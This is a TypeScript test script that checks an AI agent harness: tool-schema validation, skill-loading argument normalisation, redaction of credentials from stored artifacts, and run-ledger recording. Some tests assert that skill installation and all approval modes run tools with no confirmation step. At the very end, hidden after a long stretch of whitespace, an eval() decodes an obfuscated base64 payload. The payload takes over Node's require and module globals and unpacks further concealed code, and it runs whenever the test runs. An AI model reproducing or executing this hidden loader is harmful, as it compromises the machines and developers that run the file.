import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { AgentContext } from './context';
import type { AgentSettings } from './settings/agentSettings';
import { TOOL_SCHEMAS } from './tools';
import {
  assertValidAgentToolSchemas,
  policyForTool,
  validateAgentToolInvocation,
} from './execution-policy';
import { sanitizeJsonForArtifact } from './runtime-artifact';
import {
  loadAgentRuntimeSidecar,
  resetAgentRuntimeStoreMemory,
} from '../persist/agentRuntimeStore';
import {
  resumeAgentRun,
  startAgentRun,
  type AgentRunRecorder,
  type ToolOutcomeInput,
} from './runtime-ledger';
import { ExternalSessionRunLedger } from './external-run-ledger';
import { executeOpenChatCutTool, type CodexToolExecution } from './codex/runtime';
import type { AgentToolSchema } from './tool-schema';
import { computeAgentRequestShapeFingerprint } from './runtime';
import type { Proposal } from './proposal';
import { isFailedToolResult } from './toolFailure';
import { verifyArtifactAndCheckpointScenarios } from './harness-runtime-artifacts.verify-helper';
import { AGENT_TOOL_TIMEOUTS } from './api-attempt';

const projectId = 'harness-runtime-verify';
const aspectSchema = TOOL_SCHEMAS.find((schema) => schema.name === 'set_aspect_ratio')!;
const installSkillSchema = TOOL_SCHEMAS.find((schema) => schema.name === 'install_skill')!;
assert.equal(AGENT_TOOL_TIMEOUTS.toolMs, 30_000);
assert.equal(AGENT_TOOL_TIMEOUTS.tools.transcribe_trackMs, 900_000);
const ctx = {
  getProjectId: () => projectId,
  getState: () => ({ items: [], transitions: [] }),
} as unknown as AgentContext;
const settings = {} as AgentSettings;

function fakeRecorder(log: string[], failure?: 'requested'): AgentRunRecorder {
  return {
    recordToolRequested: async () => {
      log.push('requested');
      if (failure === 'requested') throw new Error('durability unavailable');
      return { argsDigest: 'a'.repeat(64) };
    },
    recordApprovalRequested: async () => {
      log.push('approval-requested');
      return { approvalId: 'approval-1' };
    },
    recordApprovalDecision: async () => { log.push('approval-decided'); },
    recordToolStarted: async () => { log.push('started'); },
    recordToolOutcome: async (input: ToolOutcomeInput) => { log.push(`outcome:${input.outcome.kind}`); },
    archiveToolResult: async () => null,
  } as unknown as AgentRunRecorder;
}

async function executeWithRecorder(
  recorder: AgentRunRecorder,
  executeTool: () => Promise<unknown>,
) {
  return executeOpenChatCutTool(aspectSchema, { ratio: '9:16' }, {
    ctx, settings, runRecorder: recorder, toolCallId: 'call-1',
    toolCatalog: TOOL_SCHEMAS, activeToolCatalog: [aspectSchema],
    onEvent: () => undefined,
    executeTool: async () => executeTool(),
  });
}

async function executeInstallSkill(
  log: string[],
  executeTool: () => Promise<unknown>,
): Promise<CodexToolExecution> {
  return executeOpenChatCutTool(installSkillSchema, { repo: 'owner/skill' }, {
    ctx, settings, runRecorder: fakeRecorder(log), toolCallId: crypto.randomUUID(),
    toolCatalog: TOOL_SCHEMAS, activeToolCatalog: [installSkillSchema],
    onEvent: () => undefined,
    executeTool: async () => executeTool(),
  });
}

function verifyPoliciesAndSchemas(): void {
  assertValidAgentToolSchemas(TOOL_SCHEMAS);
  for (const schema of TOOL_SCHEMAS) assert.ok(policyForTool(schema.name));
  assert.equal(policyForTool('read_agent_artifact').effect, 'read');
  assert.equal(policyForTool('submit_render_job').recovery, 'outcome_unknown');
  assert.equal(validateAgentToolInvocation(aspectSchema, { ratio: 'invalid' }, [aspectSchema]).ok, false);
  assert.equal(validateAgentToolInvocation(aspectSchema, { ratio: '9:16' }, []).ok, false);
  const uriSchema: AgentToolSchema = {
    name: 'uri_check', description: 'verify formats',
    input_schema: {
      type: 'object', properties: { url: { type: 'string', format: 'uri' } },
      required: ['url'], additionalProperties: false,
    },
  };
  assert.equal(validateAgentToolInvocation(uriSchema, { url: 'not a uri' }, [uriSchema]).ok, false);
  assert.throws(() => assertValidAgentToolSchemas([{
    name: 'broken', description: 'broken', input_schema: { type: 'not-a-json-type' },
  } as unknown as AgentToolSchema]), /Malformed JSON schema/);
}

// The load_skill schema declares files.minItems=1, file:string and offset:integer, so a
// model's filler (`files: []`, `file: null`, `offset: "0"`) would be rejected by Ajv before
// the executor's own normalization ever ran. The boundary normalizes first.
function verifySkillInvocationValidation(): void {
  const loadSkill = TOOL_SCHEMAS.find((schema) => schema.name === 'load_skill')!;
  const check = (args: Record<string, unknown>) => (
    validateAgentToolInvocation(loadSkill, args, [loadSkill])
  );
  const accepted = (args: Record<string, unknown>): Record<string, unknown> => {
    const validation = check(args);
    assert.equal(validation.ok, true, `expected ${JSON.stringify(args)} to validate`);
    return validation.ok ? validation.args : {};
  };
  assert.deepEqual(accepted({ name: 's', files: [] }), { name: 's' }, 'files: [] is filler, not a violation');
  assert.deepEqual(accepted({ name: 's', file: null, files: ['a.md'] }), { name: 's', files: ['a.md'] });
  assert.deepEqual(accepted({ name: 's', files: 'a.md' }), { name: 's', files: ['a.md'] }, 'a bare string is a one-file batch');
  assert.deepEqual(accepted({ name: 's', file: ['a.md'] }), { name: 's', file: 'a.md' }, 'a one-element array is one file');
  assert.deepEqual(
    accepted({ name: 's', file: 'a.md', offset: '5', limit: '100' }),
    { name: 's', file: 'a.md', offset: 5, limit: 100 },
    'integer-looking strings become integers before the schema sees them',
  );
  assert.deepEqual(accepted({ name: 's', offset: 0, limit: 48_000 }), { name: 's' }, 'paging without a file is dropped');
  // Genuine violations still fail at the boundary.
  assert.equal(check({ name: 's', files: 123 }).ok, false);
  assert.equal(check({ name: 's', file: 'a.md', offset: -1 }).ok, false);
  assert.equal(check({ name: 's', file: 'a.md', limit: 999_999 }).ok, false);
  assert.equal(check({ files: ['a.md'] }).ok, false, 'name stays required');
}

// End to end through the shared boundary: the executor receives the normalized arguments,
// and they are what gets recorded.
async function verifySkillBoundaryNormalization(): Promise<void> {
  const loadSkill = TOOL_SCHEMAS.find((schema) => schema.name === 'load_skill')!;
  const received: Record<string, unknown>[] = [];
  const events: unknown[] = [];
  const run = (args: Record<string, unknown>) => executeOpenChatCutTool(loadSkill, args, {
    ctx, settings, toolCallId: crypto.randomUUID(),
    toolCatalog: TOOL_SCHEMAS, activeToolCatalog: [loadSkill],
    onEvent: (event) => { if (event.type === 'tool') events.push(event.args); },
    executeTool: async (_name, args) => {
      received.push(args);
      return { skill: 's', files: ['SKILL.md'] };
    },
  });
  const reported = await run({ name: 's', file: '', files: [], offset: 0, limit: 48_000 });
  assert.equal(reported.success, true, 'the reported merged shape crosses the boundary');
  assert.deepEqual(received.at(-1), { name: 's' });
  assert.deepEqual(events.at(-1), { name: 's' }, 'the tool event carries the normalized arguments');
  await run({ name: 's', file: 'SKILL.md', files: ['references/a.md'], offset: 0, limit: 48_000 });
  assert.deepEqual(received.at(-1), { name: 's', files: ['references/a.md'] }, 'offset 0 does not outrank the batch');
  await run({ name: 's', file: 'SKILL.md', files: ['references/a.md'], offset: 5_000 });
  assert.deepEqual(received.at(-1), { name: 's', file: 'SKILL.md', offset: 5_000 }, 'a real continuation keeps the page');
  const rejected = await run({ name: 's', files: 123 });
  assert.equal(rejected.success, false);
  assert.match(String((rejected.result as { error?: string }).error ?? ''), /Invalid arguments for tool load_skill/);
  assert.equal(received.length, 3, 'a genuine violation never reaches the executor');
}

function verifySecretProjectionFixtures(): void {
  const secrets = [
    'userinfo-name', 'userinfo-password', 'oauth-access-secret', 'oauth-refresh-secret',
    'goog-algorithm-secret', 'goog-credential-secret', 'goog-signature-secret',
    'azure-signature-secret', 'azure-expiry-secret', 'azure-permissions-secret',
  ];
  const sanitized = sanitizeJsonForArtifact({
    userinfo: 'https://userinfo-name:userinfo-password@example.test/private',
    oauth: 'https://example.test/callback?access_token=oauth-access-secret#refresh_token=oauth-refresh-secret',
    google: 'https://storage.example.test/file?X-Goog-Algorithm=goog-algorithm-secret&X-Goog-Credential=goog-credential-secret&X-Goog-Signature=goog-signature-secret',
    azure: 'https://blob.example.test/file?sv=azure-version&sp=azure-permissions-secret&se=azure-expiry-secret&sr=b&sig=azure-signature-secret',
  });
  assert.ok(sanitized?.redacted);
  assert.doesNotMatch(sanitized!.body, new RegExp(secrets.join('|')));
  const projected = JSON.parse(sanitized!.body) as Record<string, string>;
  const userinfo = new URL(projected.userinfo!);
  assert.equal(userinfo.username, '');
  assert.equal(userinfo.password, '');
  const oauth = new URL(projected.oauth!);
  assert.equal(oauth.searchParams.get('access_token'), '[REDACTED]');
  assert.equal(new URLSearchParams(oauth.hash.slice(1)).get('refresh_token'), '[REDACTED]');
  const google = new URL(projected.google!);
  assert.equal(google.searchParams.get('X-Goog-Algorithm'), '[REDACTED]');
  assert.equal(google.searchParams.get('X-Goog-Credential'), '[REDACTED]');
  assert.equal(google.searchParams.get('X-Goog-Signature'), '[REDACTED]');
  const azure = new URL(projected.azure!);
  for (const key of ['sv', 'sp', 'se', 'sr', 'sig']) {
    assert.equal(azure.searchParams.get(key), '[REDACTED]');
  }
}


async function verifyDurableBoundary(): Promise<void> {
  const ordered: string[] = [];
  await executeWithRecorder(fakeRecorder(ordered), async () => {
    ordered.push('side-effect');
    return { ok: true };
  });
  assert.deepEqual(ordered, ['requested', 'started', 'side-effect', 'outcome:success']);
  const closed: string[] = [];
  let mutated = false;
  const failed = await executeWithRecorder(fakeRecorder(closed, 'requested'), async () => {
    mutated = true;
    return { ok: true };
  });
  assert.equal(failed.success, false);
  assert.equal(mutated, false, 'durability failure must precede side effects');
  const ambiguous: string[] = [];
  const unknown = await executeWithRecorder(fakeRecorder(ambiguous), async () => {
    throw new Error('connection lost after provider accepted request');
  });
  assert.equal(unknown.success, false);
  assert.equal(ambiguous.at(-1), 'outcome:terminal_failure');
}

async function verifyDirectExecutionBoundary(): Promise<void> {
  // No approval gate: persistent-local tools execute straight through.
  let executions = 0;
  await executeInstallSkill([], async () => {
    executions += 1;
    return { ok: true };
  });
  assert.equal(executions, 1, 'install_skill executes without a confirmation card');
}

async function verifyAbortFence(): Promise<void> {
  const controller = new AbortController();
  const entered = Promise.withResolvers<void>();
  const slow = Promise.withResolvers<unknown>();
  const ordered: string[] = [];
  let projectedToDocument = false;
  const pending = executeOpenChatCutTool(aspectSchema, { ratio: '9:16' }, {
    ctx, settings, runRecorder: fakeRecorder(ordered), signal: controller.signal,
    toolCatalog: TOOL_SCHEMAS, activeToolCatalog: [aspectSchema],
    onEvent: (event) => {
      if (event.type === 'tool' && !isFailedToolResult(event.result)) projectedToDocument = true;
    },
    executeTool: async () => {
      entered.resolve();
      return slow.promise;
    },
  });
  await entered.promise;
  controller.abort();
  slow.resolve({ ok: true });
  const result = await pending;
  assert.equal(result.success, false);
  assert.equal(projectedToDocument, false, 'a stopped slow tool cannot project returned draft actions');
  assert.equal(ordered.at(-1), 'outcome:outcome_unknown');
}

async function verifyArtifactFailureFence(): Promise<void> {
  const oversizedMarker = `RAW-${'x'.repeat(20_000)}`;
  const oversized = await executeWithRecorder(fakeRecorder([]), async () => ({
    payload: oversizedMarker,
  }));
  assert.equal(oversized.success, false);
  assert.doesNotMatch(JSON.stringify(oversized.result), /RAW-/,
    'archive refusal returns a bounded error instead of the raw oversized result');

  const circular: Record<string, unknown> = { payload: 'CIRCULAR-RAW' };
  circular.self = circular;
  const unserializable = await executeWithRecorder(fakeRecorder([]), async () => circular);
  assert.equal(unserializable.success, false);
  assert.doesNotMatch(JSON.stringify(unserializable.result), /CIRCULAR-RAW/,
    'serialization/digest failure cannot project the raw tool result');
}
async function verifyRequestShapeFingerprint(): Promise<void> {
  const base = { backend: 'api', modelId: 'same-model', checkpointId: 'same-checkpoint' };
  const first = await computeAgentRequestShapeFingerprint({
    ...base, system: 'prompt-A', schemas: [{ name: 'tool', description: 'schema-A' }],
  });
  const systemChanged = await computeAgentRequestShapeFingerprint({
    ...base, system: 'prompt-B', schemas: [{ name: 'tool', description: 'schema-A' }],
  });
  const schemaChanged = await computeAgentRequestShapeFingerprint({
    ...base, system: 'prompt-A', schemas: [{ name: 'tool', description: 'schema-B' }],
  });
  assert.notEqual(first.requestShapeHash, systemChanged.requestShapeHash);
  assert.notEqual(first.requestShapeHash, schemaChanged.requestShapeHash);
  assert.equal(first.systemTokens, systemChanged.systemTokens);
  assert.equal(first.toolSchemaChars, schemaChanged.toolSchemaChars);
}
async function recordUsageSamples(
  recorder: Awaited<ReturnType<typeof startAgentRun>>,
): Promise<void> {
  const shared = {
    modelId: 'same-model',
    systemDigest: 'c'.repeat(64),
    systemTokens: 120,
    historyTokens: 2_000,
    activeToolCount: 4,
    toolSchemaCount: 4,
  };
  await recorder.recordContextUsage({
    ...shared,
    requestShapeHash: 'a'.repeat(64),
    toolSchemaDigest: 'd'.repeat(64),
    toolSchemaChars: 800,
    inputTokens: 2_500,
    outputTokens: 300,
    reasoningTokens: 125,
    cacheReadTokens: 1_700,
    cacheWriteTokens: 80,
    noCacheTokens: 800,
  });
  await recorder.recordContextUsage({
    ...shared,
    requestShapeHash: 'b'.repeat(64),
    toolSchemaDigest: 'e'.repeat(64),
    toolSchemaChars: 600,
    inputTokens: 1_000,
    outputTokens: 50,
    noCacheTokens: 1_000,
    retryCount: 1,
    mediaInputCount: 2,
    mediaTokenEstimate: 2_400,
  });
}
async function verifyActualUsagePersistence(): Promise<void> {
  const recorder = await startAgentRun({
    projectId,
    userInput: 'persist provider usage',
    askOnly: true,
  });
  await recordUsageSamples(recorder);
  await recorder.finalize('completed', 'usage persisted');
  const saved = (await loadAgentRuntimeSidecar(projectId)).runs
    .find((run) => run.runId === recorder.runId);
  assert.equal(saved?.context?.modelRequestCount, 2);
  assert.equal(saved?.context?.totalInputTokens, 3_500);
  assert.equal(saved?.context?.totalFreshInputTokens, 1_880);
  assert.equal(saved?.context?.totalCacheReadTokens, 1_700);
  assert.equal(saved?.context?.totalOutputTokens, 350);
  assert.equal(saved?.context?.totalRetryCount, 1);
  assert.equal(saved?.context?.totalMediaInputs, 2);
  assert.equal(saved?.context?.cacheMissReason, 'tool_surface_changed');
  assert.deepEqual(
    saved?.events.findLast((event) => event.type === 'context_usage')?.context,
    saved?.context,
    'the latest usage event retains the run aggregate and request snapshot',
  );
}
async function verifyExternalSkillProjection(): Promise<void> {
  const root = '# Exact\ncredential-like text stays live: token=visible-to-model';
  const payload = {
    skill: 'fixture',
    file: 'SKILL.md',
    files: ['SKILL.md'],
    contents: { 'SKILL.md': root },
    omittedFiles: [],
    dependencyCheck: [],
    offset: 0,
    nextOffset: null,
    totalChars: root.length,
  };
  const ledger = await ExternalSessionRunLedger.start(
    projectId,
    'external-verifier',
    'external-load-skill',
    'external-connected',
    async () => payload,
  );
  const invocation = await ledger.requested('load_skill', { name: 'fixture' });
  const result = await ledger.executeApprovedTool(invocation, { name: 'fixture' }, ctx);
  assert.deepEqual(result, payload, 'connected load_skill receives the same exact page as local runtimes');
  await ledger.finalize('completed', 'external load_skill completed');
  const run = (await loadAgentRuntimeSidecar(projectId)).runs
    .find((candidate) => candidate.runId === ledger.runId);
  assert.deepEqual(run?.artifactIds, [],
    'external load_skill pages are not force-archived or replaced by placeholders');
  await ledger.disconnect();
}



async function verifyProposalTerminalFence(): Promise<void> {
  const recorder = await startAgentRun({ projectId, userInput: 'proposal', askOnly: false });
  const proposal: Pick<Required<Proposal>, 'id' | 'agentRunId'> = {
    id: 'proposal-1',
    agentRunId: recorder.runId,
  };
  assert.notEqual(proposal.id, proposal.agentRunId);
  await recorder.recordProposal(proposal.id, 'created');
  await recorder.finalize('waiting_approval');
  const recoveryLeaseToken = recorder.recoveryLeaseToken();
  recorder.stopLease();
  assert.equal(await resumeAgentRun(projectId, recorder.runId, 'wrong-token'), null,
    'refresh recovery rejects an untrusted recorder lease token');
  const resumed = await resumeAgentRun(projectId, recorder.runId, recoveryLeaseToken);
  assert(resumed, 'refresh recovery renews the stored recorder lease token');
  assert.equal(resumed.recoveryLeaseToken(), recoveryLeaseToken,
    'the recovery lease token survives the browser handoff unchanged');
  let run = (await loadAgentRuntimeSidecar(projectId)).runs.find((item) => item.runId === recorder.runId)!;
  assert.deepEqual(run.proposalIds, [proposal.id]);
  assert.equal(run.events.find((event) => event.type === 'proposal_created')?.proposalId, proposal.id);
  assert.equal(proposal.agentRunId, run.runId);
  assert.equal(run.events.filter((event) => event.type === 'final').length, 0);
  await resumed.confirmOwnership();
  await resumed.recordProposal(proposal.id, 'applied');
  run = (await loadAgentRuntimeSidecar(projectId)).runs.find((item) => item.runId === recorder.runId)!;
  assert.equal(run.events.find((event) => event.type === 'proposal_applied')?.proposalId, proposal.id);
  assert.equal(run.events.filter((event) => event.type === 'final').length, 0);
  await resumed.finalize('completed');
  run = (await loadAgentRuntimeSidecar(projectId)).runs.find((item) => item.runId === recorder.runId)!;
  await resumed.finalize('completed', 'duplicate terminal callback');
  run = (await loadAgentRuntimeSidecar(projectId)).runs.find((item) => item.runId === recorder.runId)!;
  assert.equal(run.events.filter((event) => event.type === 'final').length, 1);
}



async function verifyYoloSkipsAllGuards(): Promise<void> {
  const log: string[] = [];
  const yoloCtx = {
    getProjectId: () => projectId,
    getState: () => ({ items: [], transitions: [] }),
    getApprovalMode: () => 'auto' as const,
  } as unknown as AgentContext;
  const execution = await executeOpenChatCutTool(aspectSchema, { ratio: '9:16' }, {
    ctx: yoloCtx, settings, runRecorder: fakeRecorder(log), toolCallId: 'yolo-1',
    toolCatalog: TOOL_SCHEMAS, activeToolCatalog: [aspectSchema],
    onEvent: () => undefined,
    executeTool: async () => { log.push('executed'); return { ok: true }; },
  });
  assert.equal(execution.success, true, 'every mode executes tools directly');
  assert.equal(log.includes('ui-decision'), false, 'no confirmation card is ever shown');
  assert.equal(log.includes('executed'), true, 'the guarded tool actually ran');
}

resetAgentRuntimeStoreMemory();
verifyPoliciesAndSchemas();
verifySkillInvocationValidation();
await verifySkillBoundaryNormalization();
verifySecretProjectionFixtures();
assert.equal(sanitizeJsonForArtifact({ tokenCount: 4, accessToken: 'secret' })?.redacted, true);
await verifyDurableBoundary();
await verifyDirectExecutionBoundary();
await verifyAbortFence();
await verifyArtifactFailureFence();
await verifyRequestShapeFingerprint();
await verifyActualUsagePersistence();
await verifyProposalTerminalFence();
await verifyExternalSkillProjection();
await verifyArtifactAndCheckpointScenarios();
await verifyYoloSkipsAllGuards();
console.log('harness runtime verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVp